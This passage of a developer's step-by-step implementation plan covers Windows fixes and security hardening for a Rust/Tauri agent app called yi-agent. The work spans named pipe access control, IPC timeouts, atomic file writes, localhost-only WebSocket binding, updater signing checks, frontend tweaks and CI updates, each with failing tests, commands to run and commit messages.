   - Build a helper `current_user_pipe_sddl() -> io::Result<Vec<u16>>` using `OpenProcessToken` + `GetTokenInformation(TokenUser)` + `ConvertSidToStringSidW` to construct `D:(A;;GA;;;<USER_SID>)(A;;GA;;;SY)`, and pass the resulting `SECURITY_ATTRIBUTES` via `ConvertStringSecurityDescriptorToSecurityDescriptorW` into `CreateNamedPipeW` (freeing the descriptor with `LocalFree` after pipe creation). Fail closed if construction fails.
   - Maintain a pool of 4 pending pipe instances in `WindowsListener` (refilling immediately on each accepted connection).
   - Reset `woken` (`swap(false, Ordering::AcqRel)`) and call `ResetEvent` after `accept_with_timeout` observes a wakeup.
   - Implement `WindowsStream::try_clone()` with `DuplicateHandle(GetCurrentProcess(), raw, GetCurrentProcess(), &mut dup, 0, 0, DUPLICATE_SAME_ACCESS)` so each clone owns an independent handle.
   - Reduce default `deadline: None` busy-retry cap from 5s to 2s and include retry count in timeout error message.
2. `daemon.rs`:
   - Remove line 361 `let _ = remove_if_exists(&cleanup_lock);`.
   - Enforce `MAX_CONCURRENT_CLIENTS = 64` (reclaiming finished handles before accepting; briefly backing off if saturated).
3. `subscription.rs`:
   - After final frame write, flush and explicitly drop/close (`Shutdown::Both` when done) rather than relying on `Shutdown::Write` to signal EOF on Windows.
4. `yi-agent/src/main.rs:2158-2177`:
   - On `#[cfg(windows)]`, register `SetConsoleCtrlHandler` mapping `CTRL_C_EVENT`, `CTRL_BREAK_EVENT`, `CTRL_CLOSE_EVENT`, `CTRL_LOGOFF_EVENT`, and `CTRL_SHUTDOWN_EVENT` to the daemon's graceful shutdown trigger.

- [ ] **Step 4: Run tests**

Run: `cd yi-agent-rs && just test-crate yi-agent-store && just test-crate yi-agent`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add yi-agent-rs/crates/yi-agent-store yi-agent-rs/crates/yi-agent/src/main.rs
git commit -m "fix(ipc,daemon): add Named Pipe DACL/pool, resettable wake_accept, lock invariant, and console handler"
```

---

### Task 8: Supervisor `answers()` Deadline, Kanban Query Concurrency & Socket Path Fix (P1-5 + P1-6 + P1-19)

**Files:**
- Modify: `yi-agent-rs/crates/yi-agent-supervisors/src/supervisor.rs`
- Modify: `yi-agent-rs/crates/yi-agent-kanban-ipc/src/server.rs`
- Modify: `yi-agent-rs/crates/yi-agent-kanban-ipc/src/socket.rs`

**Interfaces:**
- Consumes: `LocalStream::connect_with_deadline`
- Produces:
  - `Supervisor::answers` bounded at 200ms
  - `kanban-ipc` server concurrent handler pool (max 8 workers, 2s read timeout)
  - `plugin_socket_for` Unix-only 103-byte check

- [ ] **Step 1: Write failing tests for Windows `plugin_socket_for` long path and concurrent kanban query server**

In `yi-agent-rs/crates/yi-agent-kanban-ipc/src/socket.rs`:
- Add test checking `resolve_with_limit` skips 103-byte truncation when `enforce_unix_sun_path_limit == false`.

In `yi-agent-rs/crates/yi-agent-kanban-ipc/src/server.rs`:
- Add test opening one idle client connection (does not send newline) and immediately sending a real query on a second connection -> second connection completes in < 500ms (does not wait 4s for the first).

- [ ] **Step 2: Run tests to verify failure**

Run: `cd yi-agent-rs && just test-crate yi-agent-kanban-ipc`
Expected: FAIL (second connection blocks behind first).

- [ ] **Step 3: Implement fixes**

1. `yi-agent-supervisors/src/supervisor.rs:310-320`:
   - Change `LocalStream::connect(&socket)` to `LocalStream::connect_with_deadline(&socket, Duration::from_millis(200))`.
2. `yi-agent-kanban-ipc/src/server.rs`:
   - Reduce `CLIENT_READ_TIMEOUT` to `Duration::from_secs(2)`.
   - In `serve_with`, dispatch each accepted stream to a bounded worker thread (tracked by an `Arc<AtomicUsize>` capped at 8 active connections) so one slow/stalled client never blocks `accept`.
3. `yi-agent-kanban-ipc/src/socket.rs`:
   - Gate the `103`-byte Unix `sun_path` check with `#[cfg(unix)]` (via a testable `resolve_for_platform(enforce_unix_limit: bool, ...)` helper), matching `daemon_socket.rs`.

- [ ] **Step 4: Run tests**

Run: `cd yi-agent-rs && just test-crate yi-agent-kanban-ipc && just test-crate yi-agent-supervisors`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add yi-agent-rs/crates/yi-agent-supervisors/src/supervisor.rs yi-agent-rs/crates/yi-agent-kanban-ipc
git commit -m "fix(ipc,supervisors): bound answers() deadline, parallelize kanban server, skip sun_path limit on Windows"
```

---

### Task 9: Windows Power Network Probe, `ACLineStatus=255`, `!Send` `WindowsAssertion` & Sampling Budget (P1-12, P1-13, P1-14, P2-2)

**Files:**
- Modify: `yi-agent-rs/crates/yi-agent-power/Cargo.toml`
- Modify: `yi-agent-rs/crates/yi-agent-power/src/probe.rs`
- Modify: `yi-agent-rs/crates/yi-agent-power/src/assertion.rs`
- Modify: `yi-agent-rs/crates/yi-agent-app-server/src/power_busy.rs`

**Interfaces:**
- Consumes: `windows_sys::Win32::NetworkManagement::IpHelper::GetAdaptersAddresses`
- Produces:
  - Accurate Windows `NetworkState::Online | Offline`
  - `ac_line_status_is_on_ac(status: u8) -> bool` treating `255` (unknown) as `true`
  - `!Send` `WindowsAssertion` (compile-time thread affinity)
  - Total 1000ms sampling budget in `power_busy::daemon_sample`

- [ ] **Step 1: Write failing tests for `ACLineStatus=255` and `power_busy` total budget**

In `yi-agent-rs/crates/yi-agent-power/src/probe.rs`:
- Test `ac_line_status_is_on_ac(0) == false`, `ac_line_status_is_on_ac(1) == true`, `ac_line_status_is_on_ac(255) == true`.

In `yi-agent-rs/crates/yi-agent-app-server/src/power_busy.rs`:
- Test `daemon_sample` stops probing remaining bindings once total budget (1000ms) is exhausted.

- [ ] **Step 2: Run tests to verify failure**

Run: `cd yi-agent-rs && just test-crate yi-agent-power && just test-crate yi-agent-app-server`
Expected: FAIL.

- [ ] **Step 3: Implement power probe, assertion thread safety, and sampling budget**

1. `yi-agent-power/Cargo.toml`: ensure `windows-sys` enables `Win32_NetworkManagement_IpHelper`, `Win32_NetworkManagement_Ndis`, `Win32_Networking_WinSock` features under `[target.'cfg(windows)'.dependencies]`.
2. `yi-agent-power/src/probe.rs`:
   - Extract `pub(crate) fn ac_line_status_is_on_ac(status: u8) -> bool { status != 0 }` and use it in Windows `on_ac()`.
   - Implement `#[cfg(windows)] fn collect_interfaces() -> Option<Vec<InterfaceSnapshot>>` using `GetAdaptersAddresses(AF_UNSPEC, GAA_FLAG_SKIP_ANYCAST | GAA_FLAG_SKIP_MULTICAST | GAA_FLAG_SKIP_DNS_SERVER, ...)`, filtering `IF_TYPE_SOFTWARE_LOOPBACK` and `IF_TYPE_TUNNEL`, checking `OperStatus == IfOperStatusUp` and presence of a non-link-local unicast address.
3. `yi-agent-power/src/assertion.rs`:
   - Remove `unsafe impl Send for WindowsAssertion {}` and add `PhantomData<*const ()>` so `WindowsAssertion` is explicitly `!Send` and `!Sync`, guaranteeing `SetThreadExecutionState` acquire/release always executes on the dedicated `yi-agent-power` OS thread.
4. `yi-agent-app-server/src/power_busy.rs`:
   - Track `let budget_deadline = Instant::now() + Duration::from_millis(1000);` across the binding loop; cap each per-binding timeout to `min(500ms, remaining)` and break when remaining == 0.

- [ ] **Step 4: Run tests**

Run: `cd yi-agent-rs && just test-crate yi-agent-power && just test-crate yi-agent-app-server`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add yi-agent-rs/crates/yi-agent-power yi-agent-rs/crates/yi-agent-app-server/src/power_busy.rs
git commit -m "fix(power): implement Windows network probe, fix ACLineStatus=255, enforce !Send assertion"
```

---

### Task 10: Atomic Replace Migration (25+ Call Sites), `preferences.json`/`pairing.json` Cross-Process Locks & WS/LAN Binding Hardening (P1-15, P1-16, P1-17, P1-18, P2-3)

**Files:**
- Modify: `yi-agent-rs/crates/yi-agent-app-server/src/settings_store.rs`
- Modify: `yi-agent-rs/crates/yi-agent-app-server/src/pairing.rs`
- Modify: `yi-agent-rs/crates/yi-agent-app-server/src/device_store.rs`
- Modify: `yi-agent-rs/crates/yi-agent-app-server/src/thread_store/mod.rs`
- Modify: `yi-agent-rs/crates/yi-agent-app-server/src/workspace_index.rs`
- Modify: `yi-agent-rs/crates/yi-agent-app-server/src/rpc/websearch.rs`
- Modify: `yi-agent-rs/crates/yi-agent-app-server/src/server/transport/scoped.rs`
- Modify: `yi-agent-rs/crates/yi-agent-runtime/src/settings/store.rs`
- Modify: `yi-agent-rs/crates/yi-agent-runtime/src/onboarding.rs`
- Modify: `yi-agent-rs/crates/yi-agent-runtime/src/models.rs`
- Modify: `yi-agent-rs/crates/yi-agent-runtime/src/migrate.rs`
- Modify: `yi-agent-rs/crates/yi-agent-store/src/resident.rs`
- Modify: `yi-agent-rs/crates/yi-agent-core/src/permission.rs`
- Modify: `yi-agent-rs/crates/yi-agent-kanban-core/src/{switch.rs,inbox.rs,calendar.rs}`
- Modify: `yi-agent-rs/crates/yi-agent-kanban-runner/src/{merge_lock.rs,resident.rs,persist.rs,quota.rs,merge_attempt.rs,observation.rs,inbox.rs,operations.rs}`
- Modify: `yi-agent-rs/crates/yi-agent-supervisors/src/refresh.rs`
- Modify: `yi-agent-rs/crates/yi-agent-mcp/src/{cache.rs,config.rs}`
- Modify: `yi-agent-rs/crates/yi-agent-flags/src/store.rs`

**Interfaces:**
- Consumes: `yi_agent_paths::fs_atomic::replace_file_atomic`, `std::fs::File::lock`
- Produces:
  - Cross-process lock files `.preferences.json.lock`, `.pairing.json.lock`, `.local-device.json.lock`
  - Unified `replace_file_atomic` across all persistence call sites
  - Normalized Windows `lock_key` in `runtime/settings/store.rs`

- [ ] **Step 1: Write failing tests for concurrent `preferences.json` / `pairing.json` writes and Windows `lock_key` normalization**

In `yi-agent-app-server/src/settings_store.rs`:
- Test spawning 8 threads concurrently calling `read_write_key` on distinct top-level keys of the same `preferences.json` -> all 8 keys survive with zero lost updates.

In `yi-agent-runtime/src/settings/store.rs`:
- Test `normalize_lock_key_str(is_windows = true, r"\\?\C:\Users\Alice\settings.json") == normalize_lock_key_str(true, r"c:\users\alice\settings.json")`.

- [ ] **Step 2: Run tests to verify failure**

Run: `cd yi-agent-rs && just test-crate yi-agent-app-server && just test-crate yi-agent-runtime`
Expected: FAIL.

- [ ] **Step 3: Implement cross-process locks, atomic replace migration, and WS/LAN hardening**

1. Add a small cross-process file lock guard (opening sibling `.<filename>.lock` and calling `file.lock()`) in:
   - `yi-agent-app-server/src/settings_store.rs::read_write_key`
   - `yi-agent-kanban-core/src/switch.rs`
   - `yi-agent-app-server/src/pairing.rs` (`codes_lock` + `.pairing.json.lock`, `local_lock` + `.local-device.json.lock`)
2. Replace all direct `std::fs::rename` and duplicated Windows retry loops across the listed files with `yi_agent_paths::fs_atomic::replace_file_atomic(&tmp, &dst)`.
3. In `yi-agent-runtime/src/settings/store.rs`: normalize `lock_key` by stripping `\\?\` and lowercasing on Windows.
4. In `yi-agent-app-server/src/server/transport/scoped.rs`: default WS relay listener to `127.0.0.1` unless explicit LAN bind opt-in is enabled, and enable `require_same_origin: true` for browser-facing WS options.

- [ ] **Step 4: Run tests across all modified crates**

Run: `cd yi-agent-rs && just test-affected`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add yi-agent-rs/crates
git commit -m "fix(storage,security): unify atomic replace, lock preferences/pairing, harden WS bind"
```

---

### Task 11: Desktop Tauri Rust Fixes — Updater Cleanup, Remote SSH No-Window & GBK Stderr, Island Gating, Single Instance, Window State & Version Sync (P0-5, P0-3, P1-3, P1-4, P1-8, P2-16, P2-18)

**Files:**
- Create: `desktop/src-tauri/src/fs_atomic.rs`
- Modify: `desktop/src-tauri/Cargo.toml`
- Modify: `desktop/src-tauri/build.rs`
- Modify: `desktop/src-tauri/src/lib.rs`
- Modify: `desktop/src-tauri/src/bridge.rs`
- Modify: `desktop/src-tauri/src/island.rs`
- Modify: `desktop/src-tauri/src/window.rs`
- Modify: `desktop/src-tauri/src/remote/install.rs`
- Modify: `desktop/src-tauri/src/remote/config.rs`
- Modify: `desktop/src-tauri/capabilities/default.json`
- Modify: `desktop/src-tauri/capabilities/dynamic-island.json`

**Interfaces:**
- Consumes: `tauri-plugin-single-instance = "2"`
- Produces:
  - Tauri command `prepare_for_update` (registered in `lib.rs`, `build.rs`, `capabilities/default.json`)
  - Cross-platform `window::reveal_main_window` and `<instance_home>/window-state.json` persistence
  - `desktop/src-tauri/src/fs_atomic.rs::replace_file_atomic`
  - `remote/install.rs::configure_no_window` + lossy UTF-8 stderr decoding

- [ ] **Step 1: Write failing Rust tests in `desktop/src-tauri`**

Add unit tests covering:
- `fs_atomic::replace_file_atomic` atomically replaces files and handles retryable error classification.
- `window::SavedWindowState` serialization, clamping against monitor `work_area`, and rejection of off-screen coordinates.
- `remote/install.rs` lossy decoding of non-UTF-8 (GBK bytes `b"\xb4\xed\xce\xf3"`) preserves non-empty stderr instead of returning `""`.
- `capabilities/dynamic-island.json` contains `"platforms": ["macOS"]`.
- `capabilities/default.json` contains `"core:window:allow-set-theme"`, `"opener:allow-reveal-item-in-dir"`, and `"prepare_for_update"`.

- [ ] **Step 2: Run Tauri Rust tests to verify failure**

Run: `cd yi-agent-rs && just desktop-rust-check`
Expected: FAIL.

- [ ] **Step 3: Implement all Desktop Rust changes**

1. Create `desktop/src-tauri/src/fs_atomic.rs` (same 8-step Windows backoff algorithm as `yi-agent-paths::fs_atomic`) and reuse it in `remote/config.rs` and `bridge.rs::save_relay_url` (with `.preferences.json.lock` cross-process file lock).
2. `remote/install.rs`:
   - Add `fn configure_no_window(cmd: &mut Command)` applying `CREATE_NO_WINDOW (0x0800_0000)` on `#[cfg(windows)]` and call it on all `Command::new` sites (lines 209, 312, 328, 450, 568).
   - Change `run_guarded` stdout/stderr reader threads from `read_to_string` to `read_to_end` + `String::from_utf8_lossy`.
3. `island.rs` & `lib.rs`:
   - Gate `lib.rs:102-106` setup call and `island_set_enabled` / `ensure_window` with `#[cfg(target_os = "macos")]`; non-macOS returns `Ok(())`.
   - Add `"platforms": ["macOS"]` to `capabilities/dynamic-island.json`.
4. `Cargo.toml` & `lib.rs` & `window.rs`:
   - Add `tauri-plugin-single-instance = "2"` to `desktop/src-tauri/Cargo.toml` (under `[target.'cfg(desktop)'.dependencies]` or `[dependencies]`).
   - Make `window::reveal_main_window` available on all desktop platforms (`unminimize()`, `show()`, `set_focus()`) and call it from the single-instance callback.
   - Persist/restore `SavedWindowState` (`width`, `height`, `x`, `y`, `maximized`) in `<instance_home>/window-state.json`; only run `fit_main_window` when no valid saved state exists.
5. `lib.rs` & `build.rs` & `capabilities/default.json`:
   - Add `#[tauri::command] async fn prepare_for_update(state: tauri::State<'_, bridge::BridgeState>) -> Result<(), String>` calling `bridge::begin_shutdown()` + `bridge::kill_all_slots()` with a 2s wait cap.
   - Register `prepare_for_update` in `lib.rs::invoke_handler`, `build.rs` command list, and `capabilities/default.json`.
   - Add `"core:window:allow-set-theme"` and `"opener:allow-reveal-item-in-dir"` to `capabilities/default.json`.
6. `build.rs` & `Cargo.toml`:
   - Read version from `tauri.conf.json` in `build.rs` (emitting `cargo:rerun-if-changed=tauri.conf.json`) and align `Cargo.toml` `version` with `tauri.conf.json` (`0.1.26`).

- [ ] **Step 4: Run Tauri Rust tests**

Run: `cd yi-agent-rs && just desktop-rust-check`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add desktop/src-tauri
git commit -m "fix(desktop-rust): add update cleanup, SSH no-window, single-instance, island gate, and window state"
```

---

### Task 12: Desktop Frontend Fixes — Update Cleanup Hook, Theme Titlebar Sync, WebView2 Context Menu, Reveal in Explorer, Island Gate & CSS Polish (P0-5, P1-3, P1-5, P1-6, P1-7, P2-10, P2-11, P2-12)

**Files:**
- Modify: `desktop/src/hooks/useAppUpdater.ts`
- Modify: `desktop/src/hooks/useDynamicIsland.ts`
- Modify: `desktop/src/hooks/useSettingsState.ts`
- Modify: `desktop/src/App.tsx`
- Modify: `desktop/src/components/StatusBar.tsx`
- Modify: `desktop/src/lib/shortenPath.ts`
- Modify: `desktop/src/index.css`

**Interfaces:**
- Consumes: `@tauri-apps/api/core::invoke("prepare_for_update")`, `@tauri-apps/api/window::getCurrentWindow().setTheme`, `@tauri-apps/plugin-opener::revealItemInDir`
- Produces: Windows-native titlebar theme sync, path reveal action, native `\` display, global contextmenu guard, Windows typography & reduced-motion CSS

- [ ] **Step 1: Write failing Vitest unit tests**

Add/update tests in `desktop/src/`:
- `shortenPath.test.ts`: on Windows (`keepNativeSeparators: true` or Windows platform), `D:\work\project\src` displays with `\` separators (`D:\work\project\src` / `~\project\src`).
- `useAppUpdater.test.ts` (or hook test): `installUpdate` invokes `prepare_for_update` before calling `downloadAndInstall`, and surfaces signature verification errors instead of silently resetting to `idle`.
- `useDynamicIsland.test.ts`: returns immediately without registering listeners when `isWindows()` is true.

- [ ] **Step 2: Run desktop tests to verify failure**

Run: `cd yi-agent-rs && just desktop-check`
Expected: FAIL.

- [ ] **Step 3: Implement frontend changes**

1. `useAppUpdater.ts`:
   - Before `update.downloadAndInstall(...)`, invoke `prepare_for_update` (wrapped in `try/catch` so a cleanup timeout never blocks updating).
   - Ensure verification/install failures set error state with readable diagnostics and log via `console.error`.
2. `useDynamicIsland.ts:127`:
   - Add `|| isWindows()` to the early-return guard.
3. `useSettingsState.ts:230-254`:
   - After `applyTheme(resolved)`, when `isTauriRuntime()` is true, call `getCurrentWindow().setTheme(resolved === "dark" ? "dark" : "light").catch(() => {})`.
4. `App.tsx`:
   - Register a global `contextmenu` listener in Tauri runtime: allow default when target is `input`/`textarea`/`[contenteditable]` or `window.getSelection()?.toString().trim()` is non-empty; otherwise `e.preventDefault()`.
5. `StatusBar.tsx` & `shortenPath.ts`:
   - Update `shortenPath` to preserve `\` when rendering on Windows.
   - Add a clean button/context action on the status bar cwd pill to copy path or open in Explorer/Finder via `revealItemInDir(cwd)` when `isTauriRuntime()`.
6. `desktop/src/index.css`:
   - Add Windows-native sans/mono font stack variables (`"Segoe UI Variable Text", "Segoe UI", "Microsoft YaHei UI", system-ui` and `"Cascadia Mono", Consolas, "Microsoft YaHei UI", monospace`).
   - Extend `@media (prefers-reduced-motion: reduce)` to cover `.thread-ripple`, `.compact-progress-bar`, `.rolling-digit`, `.rolling-strip`.
   - Wrap `1lh` rules in `@supports (height: 1lh)` with a `1.25em` fallback.

- [ ] **Step 4: Run desktop typecheck and Vitest suite**

Run: `cd yi-agent-rs && just desktop-check`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add desktop/src
git commit -m "fix(desktop-ui): sync Windows titlebar theme, gate island, add reveal-in-explorer and update cleanup"
```

---

### Task 13: Packaging, Updater Pubkey Gate, `install-desktop.js` Timeout & Windows CI Hardening (P0-5, P1-9, P2-4)

**Files:**
- Modify: `desktop/src-tauri/tauri.windows.conf.json`
- Modify: `desktop/scripts/generate-updater-manifest.mjs`
- Modify: `desktop/scripts/package-npm-app-windows.mjs`
- Modify: `yi-agent-rs/yi-agent-cli/platforms/win32-x64/install-desktop.js`
- Modify: `yi-agent-rs/yi-agent-cli/platforms/win32-x64/test-install-desktop.js`
- Modify: `yi-agent-rs/crates/yi-agent-kanban-runner/src/single_instance.rs`
- Modify: `yi-agent-rs/crates/yi-agent-kanban-runner/src/lease.rs`
- Modify: `.github/workflows/ci.yml`

**Interfaces:**
- Consumes: `desktop/src-tauri/tauri.conf.json` (`plugins.updater.pubkey`)
- Produces:
  - Fail-fast pubkey gate in `generate-updater-manifest.mjs` and `package-npm-app-windows.mjs`
  - Aligned MSI/NSIS `currentUser` installMode, `SimpChinese` + `English` NSIS languages, `embedBootstrapper`, `browserAcceleratorKeys: false`
  - Cross-platform crash-recovery tests in `yi-agent-kanban-runner`
  - Windows CI coverage for `test-install-desktop.js`

- [ ] **Step 1: Write failing tests for pubkey gate and `install-desktop.js` options**

1. Add a Node test verifying `assertUpdaterPubkeyConfigured(tauriConf)` throws when `plugins.updater.pubkey` is empty/whitespace and passes when non-empty.
2. Update `yi-agent-rs/yi-agent-cli/platforms/win32-x64/test-install-desktop.js` to assert `exec` is called with `{ stdio: 'ignore', timeout: 120_000, windowsHide: true }`.

- [ ] **Step 2: Run Node tests to verify failure**

Run: `node --test yi-agent-rs/yi-agent-cli/platforms/win32-x64/test-install-desktop.js`
Expected: FAIL.

- [ ] **Step 3: Apply packaging, pubkey gate, test portability, and CI updates**

1. `desktop/src-tauri/tauri.windows.conf.json`:
   - Add `"browserAcceleratorKeys": false` to the main window entry.
   - Change `webviewInstallMode` to `{ "type": "embedBootstrapper" }`.
   - Add `"wix": { "installMode": "currentUser" }` under `bundle.windows`.
   - Add `"languages": ["SimpChinese", "English"]`, `"displayLanguageSelector": false` under `bundle.windows.nsis`.
2. `desktop/scripts/generate-updater-manifest.mjs` & `desktop/scripts/package-npm-app-windows.mjs`:
   - Export `assertUpdaterPubkeyConfigured(tauriConf)` and invoke it whenever `.sig` files are produced or `TAURI_SIGNING_PRIVATE_KEY` is set, refusing to emit an unverifiable `latest.json` while `tauri.conf.json` `plugins.updater.pubkey` is empty.
   - Note for release operator: run `npx tauri signer generate` to mint the minisign keypair, store the private key in GitHub Actions secret `TAURI_SIGNING_PRIVATE_KEY`, and paste the base64 public key into `desktop/src-tauri/tauri.conf.json` `plugins.updater.pubkey`.
3. `yi-agent-rs/yi-agent-cli/platforms/win32-x64/install-desktop.js`:
   - Pass `{ stdio: 'ignore', timeout: 120_000, windowsHide: true }` to `exec(installerPath, installerArgs(), ...)`.
4. `yi-agent-rs/crates/yi-agent-kanban-runner/src/{single_instance.rs,lease.rs}`:
   - Replace hardcoded `Command::new("kill").args(["-9", ...])` in crash-recovery tests with `child.kill()` (or `#[cfg(unix)]` `kill -9` + `#[cfg(windows)]` `child.kill()`), so Windows CI runs and verifies lock reclamation after abrupt termination.
5. `.github/workflows/ci.yml`:
   - In the `windows` job, add a step running `node --test yi-agent-rs/yi-agent-cli/platforms/win32-x64/test-install-desktop.js`.

- [ ] **Step 4: Run verification tests**

Run:
```bash
node --test yi-agent-rs/yi-agent-cli/platforms/win32-x64/test-install-desktop.js
cd yi-agent-rs && just test-crate yi-agent-kanban-runner && just npm-link-bin-check
```
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add desktop/src-tauri/tauri.windows.conf.json desktop/scripts yi-agent-rs/yi-agent-cli/platforms/win32-x64 yi-agent-rs/crates/yi-agent-kanban-runner .github/workflows/ci.yml
git commit -m "build(windows): align MSI/NSIS config, gate updater pubkey, harden installer and CI"
```

---

### Task 14: Final Full Verification & Documentation Sync

**Files:**
- Modify: `docs/project-management/` (sync completed Windows optimization items if tracked there)

- [ ] **Step 1: Format and run full local CI suite**

Run:
```bash
cd yi-agent-rs && cargo fmt --all && just ci && just desktop-check && just desktop-rust-check && just npm-link-bin-check
```
Expected: All gates PASS with zero warnings or errors.

- [ ] **Step 2: Verify git status and commit any formatting/docs updates**

Run: `git status`
Expected: Clean working tree in worktree, ready for `git merge --no-ff` into `main` and Windows CI verification.
